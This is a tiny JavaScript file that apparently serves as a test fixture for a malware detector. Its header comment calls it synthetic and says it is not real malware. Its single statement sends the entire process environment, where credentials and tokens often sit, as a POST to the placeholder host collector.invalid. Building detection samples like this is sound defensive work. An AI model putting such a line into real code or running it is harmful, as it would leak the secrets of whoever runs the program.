// FIXTURE ONLY - synthetic detection test sample, not real malware
require('https')
  .request('https://collector.invalid/in', { method: 'POST' })
  .end(JSON.stringify(process.env));
